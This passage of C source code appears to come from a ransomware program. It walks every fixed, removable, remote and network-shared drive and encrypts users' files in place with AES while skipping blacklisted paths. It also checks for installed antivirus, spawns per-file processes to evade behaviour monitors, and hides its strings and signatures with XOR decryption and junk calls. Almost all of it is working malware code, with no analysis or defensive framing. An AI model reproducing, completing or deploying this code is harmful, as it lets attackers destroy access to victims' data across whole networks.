		Readed = RCmdPromtReadCommand(hCmdPromptOut, CmdBuf, CmdBufSize);
		char* c = CmdBuf, *m = c + Readed - 3;

		for (;(c < m) && !((c[0] == '\r') && (c[1] == '\n') && (c[2] == '-')); c++);
		c += 3;
		for (; c < m; c++) {
			if ((c[0] == '\r') && (c[1] == '\n')) { //Find \r\n
				c += 2;
				char* StartFolderName = c;
				for (; (c < m) && !(((c[0] == ' ') && (c[1] == ' ')) || ((c[0] == '\t') && (c[1] == '\t')) || (c[0] == '\r'));c++);//Skip to "  "
				if (*c == '\r')
					break;
				char* EndFolderName = c;
				if (StartFolderName < EndFolderName) {
					*EndFolderName = '\0';
					size_t FolderStrSize = (EndFolderName - StartFolderName) + 1;
					Rmemcpy(IpCurPos, StartFolderName, FolderStrSize);
					IpCurPos += FolderStrSize;
				}
			}
		}
		*IpCurPos = '\0';
		IpCurPos++;
	}
	RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)AllIPPtrs, (DWORD)IsEncrypt, (DWORD)GlobHwnd);

	RCloseCmdPromt(hCmdPromptIn, hCmdPromptOut, hCmdPrompt);

	RRandNops(R_RANDOM8, __COUNTER__);

	//Enum hosts shared folders, and encrypt or decrypt files
	LPWSTR Addr = (LPWSTR)CmdBuf;
	char* CurFolder = NetFolders;
	for (DWORD i = 0; i < CountIp; i++) { //enum net IPs and names
		int ConvertRes = API(MultiByteToWideChar)(CP_OEMCP, 0, AllIPPtrs[i], -1, Addr, CmdBufSize / sizeof(WCHAR));
		if (ConvertRes <= 0)
			continue;
		RRandNops(R_RANDOM9, __COUNTER__);
		LPWSTR FolderName = Addr + (ConvertRes + 1);

		for ( ; *CurFolder != '\0'; CurFolder += (Rstrlen(CurFolder) + 1)) { //enum folders
			ConvertRes = API(MultiByteToWideChar)(CP_OEMCP, 0, CurFolder, -1, FolderName, CmdBufSize / sizeof(WCHAR));
			if (ConvertRes <= 0)
				continue;

			RRandNops(R_RANDOM1, __COUNTER__);

			Rwcscpy(GlobDirBuf, L"\\\\");
			Rwcscat(GlobDirBuf, Addr);
			Rwcscatchr(GlobDirBuf, L'\\');
			Rwcscat(GlobDirBuf, FolderName);

			REnumFilesAndEncryptOrDecrypt();

		}
		CurFolder++;
	}

	RRandNops(R_RANDOM10, __COUNTER__);
lblHeapFreeAndOut:
	API(HeapFree)(hHeap, 0, CmdBuf);
	API(HeapFree)(hHeap, 0, AllIP);
	API(HeapFree)(hHeap, 0, AllIPPtrs);

	RRandApiCall(R_RANDOM6, __COUNTER__, (DWORD)AllIPPtrs, (DWORD)IsEncrypt, (DWORD)GlobHwnd);
}

#endif

#ifndef R_SINGLE_THREAD

static DWORD CountProcessors = 0;

static HANDLE* ProcessesHandles = NULL;
static DWORD CurrentCountProcesses = 0;

typedef struct R_WORKER_DATA {
	HANDLE EventReady;
	HANDLE EventComplited;
	HANDLE CurThread;

	wchar_t* FilePath;
	wchar_t NewExtension[256 + R_RANDOM_ADD_ARRAY_SIZE_1];
	BOOL IsEncrypt;
}R_WORKER_DATA;

static R_WORKER_DATA* WorkersData = NULL;
static HANDLE* CompliteWorkersHandles = NULL;

#endif

static void CALL_TYPE2 REnumDisksAndEncryptOrDecryptFiles(BOOL IsEncrypt) {
    WCHAR DrivesBuf[512 + R_RANDOM_ADD_ARRAY_SIZE_2];
	WCHAR EnvirDriveBuf[32 + R_RANDOM_ADD_ARRAY_SIZE_3];
	WCHAR SystemDrive[10 + R_RANDOM_ADD_ARRAY_SIZE_1];

#ifndef R_SINGLE_THREAD
	SYSTEM_INFO SysInfo;
	if (CountProcessors == 0) {
		API(GetSystemInfo)(&SysInfo);
		RRandNops(R_RANDOM3, __COUNTER__);
		CountProcessors = SysInfo.dwNumberOfProcessors;
	}
#endif

	/////////////////Start decrypt const strings
#ifndef R_SKIP_ENUM_FILES_BY_HASH
	int StringsSize = 0;

	RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)DrivesBuf, (DWORD)IsEncrypt, (DWORD)GlobHwnd);
	R_GET_ENCRYPTED_STRING_SIZE(R_ENCRYPTED_BLACKLIST_DIRS_AND_FILES, StringsSize);

	GlobBlacklistedDirsAndFiles = API(HeapAlloc)(API(GetProcessHeap)(), 0, StringsSize + (R_RANDOM1 % 4096) + 10);

	R_DECRYPT_CONST_STRING(GlobBlacklistedDirsAndFiles, R_ENCRYPTED_BLACKLIST_DIRS_AND_FILES);

	RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)DrivesBuf, (DWORD)IsEncrypt, (DWORD)GlobHwnd);
	R_GET_ENCRYPTED_STRING_SIZE(R_ENCRYPTED_BLACKLIST_EXTENSIONS, StringsSize);

	GlobBlacklistedExtensions = API(HeapAlloc)(API(GetProcessHeap)(), 0, StringsSize + (R_RANDOM1 % 4096) + 10);

	R_DECRYPT_CONST_STRING(GlobBlacklistedExtensions, R_ENCRYPTED_BLACKLIST_EXTENSIONS);
#endif
	//////////////////End decrypt const strings

	//////////Anti-PDM checking
	if (IsEncrypt) {
		RRandNops(R_RANDOM4, __COUNTER__);
		API(CryptGenRandom)(GlobhProv, sizeof(GlobIsEncDecAntiPDM), &GlobIsEncDecAntiPDM);

		GlobIsEncDecAntiPDM = GlobIsEncDecAntiPDM & 1;
		RRandNops(R_RANDOM3, __COUNTER__);

		if (!GlobIsEncDecAntiPDM)
			GlobIsEncDecAntiPDM = RGetInstalledAV() != 0;
	} else { //Decrypt only Anti-PDM (Start process for decrypt each file)
		GlobIsEncDecAntiPDM = TRUE;
	}
	//////////End anti-PDM checking

#ifndef R_WITHOUT_MOUNT_HIDDEN_VOLUMES
	RMountHiddenVolumes();
#endif

	API(GetLogicalDriveStringsW)(sizeof(DrivesBuf) / sizeof(DrivesBuf[0]), DrivesBuf);
    RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)DrivesBuf, (DWORD)IsEncrypt, (DWORD)GlobHwnd);
    GlobIsEncrypt = IsEncrypt;
    RRandNops(R_RANDOM3, __COUNTER__);

	//In starting encrypt system drive (C:\\)
	GlobDirBuf[0] = L'\0';
	R_DECRYPT_CONST_STRING(EnvirDriveBuf, R_ENCRYPTED_STRING_SYSTEMDRIVE); // L"%SystemDrive%\\" 
	API(ExpandEnvironmentStringsW)(EnvirDriveBuf, SystemDrive, sizeof(SystemDrive) / sizeof(SystemDrive[0]));

	Rwcscpy(GlobDirBuf, SystemDrive);
	REnumFilesAndEncryptOrDecrypt();

	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)DrivesBuf, (DWORD)IsEncrypt, (DWORD)GlobHwnd);
	RRandNops(R_RANDOM1, __COUNTER__);
	//Enum hard disks and encrypt them
    for (WCHAR* CurDisk = DrivesBuf; *CurDisk != L'\0'; CurDisk += (Rwcslen(CurDisk) + 1)) {
		if (Rwcsicmp(CurDisk, SystemDrive) != 0) { //If drive is not a %SystemDrive%\\ 
			switch (API(GetDriveTypeW)(CurDisk)){
			case DRIVE_FIXED:  //Is hard drive
				Rwcscpy(GlobDirBuf, CurDisk);
				REnumFilesAndEncryptOrDecrypt();
				break;
			}
		}
        RRandNops(R_RANDOM4, __COUNTER__);
    }
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)DrivesBuf, (DWORD)IsEncrypt, (DWORD)GlobHwnd);
	//Enum remote or removeble devices and encrypt them
	for (WCHAR* CurDisk = DrivesBuf; *CurDisk != L'\0'; CurDisk += (Rwcslen(CurDisk) + 1)) {
		if (Rwcsicmp(CurDisk, SystemDrive) != 0) { //If drive is not a %SystemDrive%\\ 
			switch (API(GetDriveTypeW)(CurDisk)) {
			case DRIVE_REMOVABLE: //Is flash
			case DRIVE_REMOTE: //Is remote disk
				Rwcscpy(GlobDirBuf, CurDisk);
				REnumFilesAndEncryptOrDecrypt();
				break;
			}
		}
		RRandNops(R_RANDOM5, __COUNTER__);
	}

#ifndef R_WITHOUT_NET_ENCRYPT
	RNetEnumFiles(IsEncrypt);
#endif
#ifndef R_WITHOUT_WNET_ENCRYPT
	RWNetEnumFiles(NULL, IsEncrypt);
#endif

#ifndef R_SINGLE_THREAD
	RWaitEndEncryptOrDecryptWork();
#endif

#ifndef R_SKIP_ENUM_FILES_BY_HASH
	API(HeapFree)(API(GetProcessHeap)(), 0, GlobBlacklistedDirsAndFiles);
	RRandNops(R_RANDOM4, __COUNTER__);
	API(HeapFree)(API(GetProcessHeap)(), 0, GlobBlacklistedExtensions);
#endif
}

static void CALL_TYPE1 REnumFilesAndEncryptOrDecrypt() { //Recursive enum all subdirectories and encrypt or decrypt files
    WIN32_FIND_DATAW FindData;
	HANDLE FindHandle;
	size_t l, l2, l3;
	wchar_t* v;
	uint32_t Hash;


    RRandNops(R_RANDOM5, __COUNTER__);
    RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)&FindData, (DWORD)GlobDirBuf, (DWORD)GlobHwnd);

    l = Rwcslen(GlobDirBuf);
	l2 = Rwcslen(RrrExtension);
    if ((l > 0) && (GlobDirBuf[l - 1] != L'\\'))
        Rwcscatchr(GlobDirBuf, L'\\');
    RRandNops(R_RANDOM5, __COUNTER__);
	Rwcscatchr(GlobDirBuf, L'*');
    FindHandle = API(FindFirstFileW)(GlobDirBuf, &FindData);
	if (FindHandle == INVALID_HANDLE_VALUE) {
		goto lblExit;
	}
    RRandNops(R_RANDOM6, __COUNTER__);
    RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)GlobDirBuf, (DWORD)GlobHwndButton1, (DWORD)GlobHwnd);
    do {
#ifdef R_SKIP_ENUM_FILES_BY_HASH
		//Skip some files or dirs by hash (used for antisignature analys)
		Hash = RCalcHashStringLowerCaseW(FindData.cFileName) ^ R_BLACKLIST_XOR;
		switch (Hash) {
			R_SWITCH_BLACKLIST_FILES_OR_DIR{
				goto lblContinue1;
			}
		}
#else
		//Skip some files or dirs by name
		for (wchar_t* c = GlobBlacklistedDirsAndFiles; *c != L'\0'; c += (Rwcslen(c) + 1)) {
			if(Rwcsicmp(c, FindData.cFileName) == 0)
				goto lblContinue1;
		}
#endif
        RRandNops(R_RANDOM7, __COUNTER__);
		GlobDirBuf[l] = L'\0';
        if ((l > 0) && (GlobDirBuf[l - 1] != L'\\'))
			Rwcscatchr(GlobDirBuf, L'\\');
        Rwcscat(GlobDirBuf, FindData.cFileName);
        RRandNops(R_RANDOM7, __COUNTER__);
        if (FindData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY){
            REnumFilesAndEncryptOrDecrypt(); //Is directory, then recursive call
        } else {
			l3 = Rwcslen(GlobDirBuf);
			RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)GlobDirBuf, (DWORD)GlobHwndButton1, (DWORD)GlobHwnd);
			if (GlobIsEncrypt) { //Is encrypt
				if (l3 >= l2) {
					RRandNops(R_RANDOM2, __COUNTER__);
					v = GlobDirBuf + (l3 - l2);
					if (Rwcsicmp(v, RrrExtension) == 0)//If file already encrypted
						goto lblContinue1;
				}
#ifdef R_SKIP_ENUM_FILES_BY_HASH
				//Skip some extensions by hash (used for antisignature analys)
				wchar_t* ExtensionFile = GlobDirBuf + l3;
				for (; ExtensionFile > (GlobDirBuf + l); ExtensionFile--)
					if (*ExtensionFile == L'.') {
						Hash = RCalcHashStringLowerCaseW(ExtensionFile) ^ R_BLACKLIST_XOR;
						switch (Hash) {
							R_SWITCH_BLACKLIST_EXTENSIONS{
								goto lblContinue1;
							}
						}
						break;
					}
#else
				//Skip some extensions by name
				wchar_t* ExtensionFile = GlobDirBuf + l3;
				for (; ExtensionFile > (GlobDirBuf + l); ExtensionFile--)
					if (*ExtensionFile == L'.') {
						for (wchar_t* c = GlobBlacklistedExtensions; *c != L'\0'; c += (Rwcslen(c) + 1)) {
							if (Rwcsicmp(c, ExtensionFile) == 0)
								goto lblContinue1;
						}
						break;
					}
#endif
			} else { //Is decrypt
				RRandNops(R_RANDOM10, __COUNTER__);
				if (l3 < l2)
					goto lblContinue1;
				v = GlobDirBuf + (l3 - l2);
				if (Rwcsicmp(v, RrrExtension) != 0) //Is file have another extension
					goto lblContinue1;
			}
			/////////////////////End check file name
			
			if (GlobIsEncDecAntiPDM)
				RCreateProcessAndEncryptOrDecryptFile(GlobDirBuf, RrrExtension, GlobIsEncrypt);
#ifndef R_SINGLE_THREAD
			else
				REncryptOrDecryptFileMultithreading(GlobDirBuf, RrrExtension, GlobIsEncrypt);
#else
			else
				REncryptOrDecryptFile(GlobDirBuf, RrrExtension, GlobIsEncrypt);
#endif
        lblContinue1:;
        }
        RRandNops(R_RANDOM7, __COUNTER__);
    } while (API(FindNextFileW)(FindHandle, &FindData));
    RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)GlobDirBuf, (DWORD)GlobDirBuf, (DWORD)GlobHwnd);
	API(FindClose)(FindHandle);
lblExit:
    RRandNops(R_RANDOM8, __COUNTER__);
	GlobDirBuf[l] = L'\0';
}

/*
	Anti-PDM encryption file
*/


static void CALL_TYPE3 RCreateProcessAndEncryptOrDecryptFile(wchar_t* FilePath, wchar_t* AddExtension, BOOL IsEncrypt) {
	PROCESS_INFORMATION pi;
	STARTUPINFOW StartInfo;
	wchar_t ArgvNewProcess[1024 + R_RANDOM_ADD_ARRAY_SIZE_3];
	char Buf[64 + R_RANDOM_ADD_ARRAY_SIZE_2];
	wchar_t BufW[64 + R_RANDOM_ADD_ARRAY_SIZE_1];

	RRandApiCall(R_RANDOM10, __COUNTER__, (DWORD)GlobHwndEdit2, (DWORD)FilePath, (DWORD)AddExtension);

	ArgvNewProcess[0] = L'\"';
	ArgvNewProcess[1] = L'\0';
	Rwcscat(ArgvNewProcess, Argv[0]);
	RRandNops(R_RANDOM1, __COUNTER__);
	Rwcscatchr(ArgvNewProcess, L'\"');
	Rwcscatchr(ArgvNewProcess, L' ');
	RRandNops(R_RANDOM2, __COUNTER__);
	Rwcscatchr(ArgvNewProcess, L'-');
	Rwcscatchr(ArgvNewProcess, (IsEncrypt)?L'e': L'd');
	RRandNops(R_RANDOM3, __COUNTER__);
	Rwcscatchr(ArgvNewProcess, L' ');

	base64_encode(FALSE, GlobCryptAES128Blob.key_bytes, GlobCryptAES128Blob.key_length, Buf, sizeof(Buf) / sizeof(Buf[0]));
	RRandNops(R_RANDOM4, __COUNTER__);

	API(MultiByteToWideChar)(CP_ACP, 0, Buf, -1, BufW, sizeof(BufW)/sizeof(BufW[0]));
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)GlobHwndEdit2, (DWORD)FilePath, (DWORD)AddExtension);
	Rwcscat(ArgvNewProcess, BufW); //Write key base64
	Rwcscatchr(ArgvNewProcess, L' ');
	Rwcscatchr(ArgvNewProcess, L'\"');
	RRandNops(R_RANDOM5, __COUNTER__);
	Rwcscat(ArgvNewProcess, AddExtension);
	Rwcscatchr(ArgvNewProcess, L'\"');
	RRandNops(R_RANDOM6, __COUNTER__);
	Rwcscatchr(ArgvNewProcess, L' ');
	Rwcscatchr(ArgvNewProcess, L'\"');
	RRandNops(R_RANDOM7, __COUNTER__);
	Rwcscat(ArgvNewProcess, FilePath);
	Rwcscatchr(ArgvNewProcess, L'\"');

	RRandNops(R_RANDOM8, __COUNTER__);
	Rmemset(&pi, 0, sizeof(pi));
	Rmemset(&StartInfo, 0, sizeof(StartInfo));
	StartInfo.cb = sizeof(StartInfo);
	if (!API(CreateProcessW)(NULL, ArgvNewProcess, NULL, NULL, FALSE, 0, NULL, NULL, &StartInfo, &pi))
		return;
	RRandNops(R_RANDOM9, __COUNTER__);
	
#ifndef R_SINGLE_THREAD
	API(CloseHandle)(pi.hThread);
	//Multiprocessing encryption
	if (ProcessesHandles == NULL)
		ProcessesHandles = API(HeapAlloc)(API(GetProcessHeap)(), 0, CountProcessors * sizeof(HANDLE) + (R_RANDOM3 % 30));

	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)GlobHwndEdit2, (DWORD)FilePath, (DWORD)AddExtension);

	ProcessesHandles[CurrentCountProcesses] = pi.hProcess;
	CurrentCountProcesses++;
	if (CurrentCountProcesses >= CountProcessors) {
		RRandNops(R_RANDOM2, __COUNTER__);

		//Wait multiple encrypt processes
		API(WaitForMultipleObjects)(CurrentCountProcesses, ProcessesHandles, FALSE, INFINITE);

		RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)GlobHwndEdit2, (DWORD)FilePath, (DWORD)AddExtension);

		for (DWORD i = 0; i < CurrentCountProcesses; ) {
			RRandNops(R_RANDOM9, __COUNTER__);
			if (API(WaitForSingleObject)(ProcessesHandles[i], 0) == WAIT_OBJECT_0) {
				API(CloseHandle)(ProcessesHandles[i]);
				CurrentCountProcesses--;
				RRandNops(R_RANDOM10, __COUNTER__);
				ProcessesHandles[i] = ProcessesHandles[CurrentCountProcesses];
			} else {
				i++;
			}
		}
	}
#else
	API(WaitForSingleObject)(pi.hProcess, 1000 * 60 * 60 * 2 + (R_RANDOM4 % 6000)); //Wait ~2 hour
	API(CloseHandle)(pi.hProcess);
	RRandNops(R_RANDOM10, __COUNTER__);
	API(CloseHandle)(pi.hThread);
#endif
}

#ifndef R_SINGLE_THREAD

static DWORD WINAPI REncryptOrDecryptFileWorker(LPVOID lpThreadParameter) {
	R_WORKER_DATA* WorkerData = (R_WORKER_DATA*)lpThreadParameter;

	RRandNops(R_RANDOM2, __COUNTER__);
	for (;;) {
		API(SetEvent)(WorkerData->EventComplited);
		RRandNops(R_RANDOM3, __COUNTER__);
		API(WaitForSingleObject)(WorkerData->EventReady, INFINITE);
		REncryptOrDecryptFile(WorkerData->FilePath, WorkerData->NewExtension, WorkerData->IsEncrypt);
		RRandNops(R_RANDOM3, __COUNTER__);
	}
	return 0;
}


static void CALL_TYPE1 REncryptOrDecryptFileMultithreading(wchar_t* FilePath, wchar_t* AddExtension, BOOL IsEncrypt) {
	if (CompliteWorkersHandles == NULL) {
		HANDLE hHeap = API(GetProcessHeap)();
		CompliteWorkersHandles = API(HeapAlloc)(hHeap, 0, CountProcessors * sizeof(HANDLE) + (R_RANDOM1 % 30));
		RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)GlobHwndEdit2, (DWORD)FilePath, (DWORD)AddExtension);
		WorkersData = API(HeapAlloc)(hHeap, 0, CountProcessors * sizeof(R_WORKER_DATA) + (R_RANDOM2 % 30));
		RRandNops(R_RANDOM1, __COUNTER__);
		for (DWORD i = 0; i < CountProcessors; i++) {
			RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)GlobHwndEdit2, (DWORD)FilePath, (DWORD)AddExtension);

			CompliteWorkersHandles[i] = WorkersData[i].EventComplited = API(CreateEventW)(NULL, TRUE, FALSE, NULL);
			WorkersData[i].EventReady = API(CreateEventW)(NULL, FALSE, FALSE, NULL);
			WorkersData[i].FilePath = API(HeapAlloc)(hHeap, 0, 1024 * 16 + (R_RANDOM1 % 1024));
			WorkersData[i].IsEncrypt = IsEncrypt;

			RRandNops(R_RANDOM2, __COUNTER__);

			WorkersData[i].CurThread = API(CreateThread)(NULL, 0, REncryptOrDecryptFileWorker, &(WorkersData[i]), 0, NULL);
		}
	}

	RRandNops(R_RANDOM3, __COUNTER__);
	API(WaitForMultipleObjects)(CountProcessors, CompliteWorkersHandles, FALSE, INFINITE);

	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)GlobHwndEdit2, (DWORD)FilePath, (DWORD)AddExtension);
	for (DWORD i = 0; i < CountProcessors; i++) {
		if (API(WaitForSingleObject)(CompliteWorkersHandles[i], 0) == WAIT_OBJECT_0) {
			RRandNops(R_RANDOM5, __COUNTER__);
			Rwcscpy(WorkersData[i].FilePath, FilePath);
			Rwcscpy(WorkersData[i].NewExtension, AddExtension);
			WorkersData[i].IsEncrypt = IsEncrypt;

			RRandNops(R_RANDOM4, __COUNTER__);

			API(ResetEvent)(CompliteWorkersHandles[i]);
			API(SetEvent)(WorkersData[i].EventReady);
			break;
		}
	}
}

static inline void CALL_TYPE3 RWaitEndEncryptOrDecryptWork() {
	if(CompliteWorkersHandles != NULL)
		API(WaitForMultipleObjects)(CountProcessors, CompliteWorkersHandles, TRUE, INFINITE);
	if((ProcessesHandles != NULL) && (CurrentCountProcesses > 0))
		API(WaitForMultipleObjects)(CurrentCountProcesses, ProcessesHandles, TRUE, INFINITE);
}

#endif

static BOOL CALL_TYPE2 REncryptOrDecryptFile(wchar_t* FilePath, wchar_t* AddExtension, BOOL IsEncrypt) {
	//OFB
	//https://en.wikipedia.org/wiki/Block_cipher_mode_of_operation

	DWORD ReadedSize, WrittenSize;
	wchar_t DestFile[1024 + R_RANDOM_ADD_ARRAY_SIZE_3];
	uint8_t Buf[BLOCK_SIZE * 16], Buf2[BLOCK_SIZE * 16];
	uint8_t InitVector[BLOCK_SIZE];
	size_t l;
	size_t l2;
	HANDLE hSrc;


	RRandApiCall(R_RANDOM8, __COUNTER__, (DWORD)FilePath, (DWORD)AddExtension, (DWORD)GlobHwnd);
	if (IsEncrypt) { //Is encrypt
		RRandNops(R_RANDOM9, __COUNTER__);
		Rwcscpy(DestFile, FilePath);
		Rwcscat(DestFile, AddExtension);
	} else { //Is decrypt
		RRandNops(R_RANDOM10, __COUNTER__);
		l = Rwcslen(FilePath);
		l2 = Rwcslen(AddExtension);
		if (l < l2)
			return FALSE;
		RRandNops(R_RANDOM1, __COUNTER__);
		Rwcscpy(DestFile, FilePath);
		DestFile[l - l2] = L'\0';
	}

	RRandNops(R_RANDOM3, __COUNTER__);
	hSrc = API(CreateFileW)(
		FilePath,
		GENERIC_READ | GENERIC_WRITE,
		FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
		NULL,
		OPEN_EXISTING,
		FILE_ATTRIBUTE_NORMAL | FILE_FLAG_RANDOM_ACCESS,
		NULL
		);
	if ((hSrc == NULL) || (hSrc == INVALID_HANDLE_VALUE))
		return FALSE;
	RRandNops(R_RANDOM4, __COUNTER__);

	if (IsEncrypt) {
		//Generate initialization vector
		API(CryptGenRandom)(GlobhProv, BLOCK_SIZE, InitVector);
	} else {
		//Read init vector from end of file
		API(SetFilePointer)(hSrc, -(BLOCK_SIZE), NULL, FILE_END);
		if (!API(ReadFile)(hSrc, InitVector, BLOCK_SIZE, &ReadedSize, NULL) || (ReadedSize < BLOCK_SIZE)) {
			API(CloseHandle)(hSrc);
			return FALSE;	
		}
		API(SetFilePointer)(hSrc, 0, NULL, FILE_BEGIN);
	}
	Rmemcpy(Buf, InitVector, BLOCK_SIZE);
	for (uint8_t* b = Buf, *m = Buf + (sizeof(Buf) - BLOCK_SIZE); b < m; b += BLOCK_SIZE) {
		Rmemcpy(b + BLOCK_SIZE, b, BLOCK_SIZE);
		*((uint32_t*)(b + BLOCK_SIZE)) = *((uint32_t*)b) + 1;
	}

	RRandApiCall(R_RANDOM10, __COUNTER__, (DWORD)FilePath, (DWORD)AddExtension, (DWORD)GlobHwnd);
	RRandNops(R_RANDOM6, __COUNTER__);

	for (;;) {
		RRandNops(R_RANDOM1, __COUNTER__);
		REncryptAES128(Buf, sizeof(Buf));
		RRandNops(R_RANDOM7, __COUNTER__);
		ReadedSize = 0;
		API(ReadFile)(hSrc, Buf2, sizeof(Buf2), &ReadedSize, NULL);

		RMemXor(Buf2, Buf, ReadedSize);
		API(SetFilePointer)(hSrc,-((LONG)ReadedSize), NULL, FILE_CURRENT);

		API(WriteFile)(hSrc, Buf2, ReadedSize, &WrittenSize, NULL);
		RRandNops(R_RANDOM8, __COUNTER__);
		if (ReadedSize < sizeof(Buf2))
			break;
	}
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)FilePath, (DWORD)AddExtension, (DWORD)GlobHwnd);
	if (IsEncrypt) {
		//Add init vector to end of file
		API(WriteFile)(hSrc, InitVector, BLOCK_SIZE, &WrittenSize, NULL);
	} else {
		//Remove init vector from end of file
		API(SetFilePointer)(hSrc, -(BLOCK_SIZE), NULL, FILE_END);
		API(SetEndOfFile)(hSrc);
	}
	RRandNops(R_RANDOM10, __COUNTER__);
	API(CloseHandle)(hSrc);
	API(MoveFileW)(FilePath, DestFile);
	RRandNops(R_RANDOM2, __COUNTER__);
	return TRUE;
}

////////////////////////////////End encrypt files


static uint32_t CALL_TYPE1 _RCodeDecrypt(const void* Source, void* Dest, uint32_t Size, uint32_t _Seed) {
    register const uint8_t* v = (uint8_t*)Source;
    register uint8_t* d = (uint8_t*)Dest;
    register uint32_t i = 0;
	register uint32_t si = 0;
    register uint32_t Seed = _Seed;
	Size = (Size ^ (uint32_t)((unsigned short)_Seed)); //Decrypt by xor size


    RRandNops(R_RANDOM2, __COUNTER__);
	//for (; i < Size; i++) {
	//    RRandNops(R_RANDOM1, __COUNTER__);
	//	d[i] = v[i];
	//}
#ifdef R_ZERO_AFTER_EACH_ENCRYPTED_BYTE
	for (; si < Size; i++, si++) {
        RRandNops(R_RANDOM1, __COUNTER__);
        d[i] = v[si] ^ (((Seed = Seed * 214013UL + 2531011UL) >> 16) & 0xff);
		si++;
    }
#else
	for (; i < Size; i++) {
		RRandNops(R_RANDOM1, __COUNTER__);
		d[i] = v[i] ^ (((Seed = Seed * 214013UL + 2531011UL) >> 16) & 0xff);
	}
#endif

	return i;
}



static int CALL_TYPE2 base64_encode(BOOL AddEq, uint8_t* SrcData, size_t SrcDataSize, char* DestStr, size_t DestStrSize) {
    unsigned char CodeChainBase64URL[sizeof("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_")];

    RRandNops(R_RANDOM1, __COUNTER__);
    R_DECRYPT_CONST_STRING(CodeChainBase64URL, R_ENCRYPTED_STRING_BASE_64_ENCODE_SEQUENCE);

    const unsigned char* CodeChain = CodeChainBase64URL;
    const unsigned char* s = (const unsigned char*)SrcData;
    size_t MaxDataSize = (DestStrSize / 4) * 3;
    const unsigned char* sm = s + min(SrcDataSize, MaxDataSize);
    unsigned char* d = (unsigned char*)DestStr;
    RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)CodeChainBase64URL, (DWORD)SrcData, (DWORD)GlobhProv);
    while ((sm - s) > 2) {
        *d++ = CodeChain[(s[0] >> 2) & 0x3f];
        *d++ = CodeChain[((s[0] & 3) << 4) | (s[1] >> 4)];
        *d++ = CodeChain[((s[1] & 0x0f) << 2) | (s[2] >> 6)];
        *d++ = CodeChain[s[2] & 0x3f];
        s += 3;
    }
    RRandNops(R_RANDOM2, __COUNTER__);
    if ((sm - s) > 0) {
        *d++ = CodeChain[(s[0] >> 2) & 0x3f];
        RRandNops(R_RANDOM3, __COUNTER__);
        RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)CodeChainBase64URL, (DWORD)SrcData, (DWORD)GlobhProv);
        if ((sm - s) == 1) {
            *d++ = CodeChain[(s[0] & 3) << 4];
            if (AddEq) *d++ = '=';
        }
        else {
            *d++ = CodeChain[((s[0] & 3) << 4) | (s[1] >> 4)];
            *d++ = CodeChain[(s[1] & 0x0f) << 2];
        }
        if (AddEq) *d++ = '=';
    }
    RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)CodeChainBase64URL, (DWORD)SrcData, (DWORD)GlobhProv);
    *d = '\0';
    return d - (unsigned char*)DestStr;
}


static int CALL_TYPE1 base64_decode(BOOL IsReadEq, const char* src_string, size_t input_length, void* dst_buf, size_t size_dst_buf) {

    char Seq[123];// = _DecodeSeqURL;

	uint32_t Size1 = 0;
    R_DECRYPT_CONST_STRING_SIZE(Seq, R_ENCRYPTED_STRING_BASE_64_DECODE_SEQUENCE, Size1);
    RRandNops(R_RANDOM1, __COUNTER__);
    if (input_length == 0)
        input_length = Rstrlen(src_string);
    RRandNops(R_RANDOM2, __COUNTER__);
    RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)src_string, (DWORD)dst_buf, (DWORD)GlobhProv);
    for (int i = 0, m = input_length; i < m; i++) {
        if (IsReadEq) {
            if ((i == (m - 1)) && (src_string[m - 1] == '='))
                continue;
            if ((i == (m - 2)) && (src_string[m - 2] == '='))
                continue;
        }
        RRandNops(R_RANDOM2, __COUNTER__);
        if (src_string[i] >= sizeof(Seq))
            return -1;
        if (Seq[src_string[i]] == 77)
            return -1;
    }
    RRandNops(R_RANDOM3, __COUNTER__);
    RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)src_string, (DWORD)dst_buf, (DWORD)GlobhProv);
    size_t a = input_length % 4;
    size_t output_len = input_length / 4 * 3;

    if (IsReadEq && (src_string[input_length - 1] == '=')) (output_len)--;
    RRandNops(R_RANDOM4, __COUNTER__);
    if (IsReadEq && (src_string[input_length - 2] == '=')) (output_len)--;
    if (!IsReadEq && a > 0) output_len += (a - 1);

    RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)src_string, (DWORD)dst_buf, (DWORD)GlobhProv);

    if (output_len > size_dst_buf)
        output_len = size_dst_buf;

    RRandNops(R_RANDOM5, __COUNTER__);

    unsigned char* d_buf = (char*)dst_buf;
    size_t j = 0;
    for (size_t i = 0; i < input_length;) {
        RRandNops(R_RANDOM6, __COUNTER__);
        uint32_t sextet_a = ((IsReadEq) ? (src_string[i] == '=') : (i >= input_length)) ? 0 & i++ : Seq[src_string[i++]];
        uint32_t sextet_b = ((IsReadEq) ? (src_string[i] == '=') : (i >= input_length)) ? 0 & i++ : Seq[src_string[i++]];
        uint32_t sextet_c = ((IsReadEq) ? (src_string[i] == '=') : (i >= input_length)) ? 0 & i++ : Seq[src_string[i++]];
        uint32_t sextet_d = ((IsReadEq) ? (src_string[i] == '=') : (i >= input_length)) ? 0 & i++ : Seq[src_string[i++]];

        RRandNops(R_RANDOM7, __COUNTER__);
        uint32_t triple = (sextet_a << 3 * 6)
            + (sextet_b << 2 * 6)
            + (sextet_c << 1 * 6)
            + (sextet_d << 0 * 6);
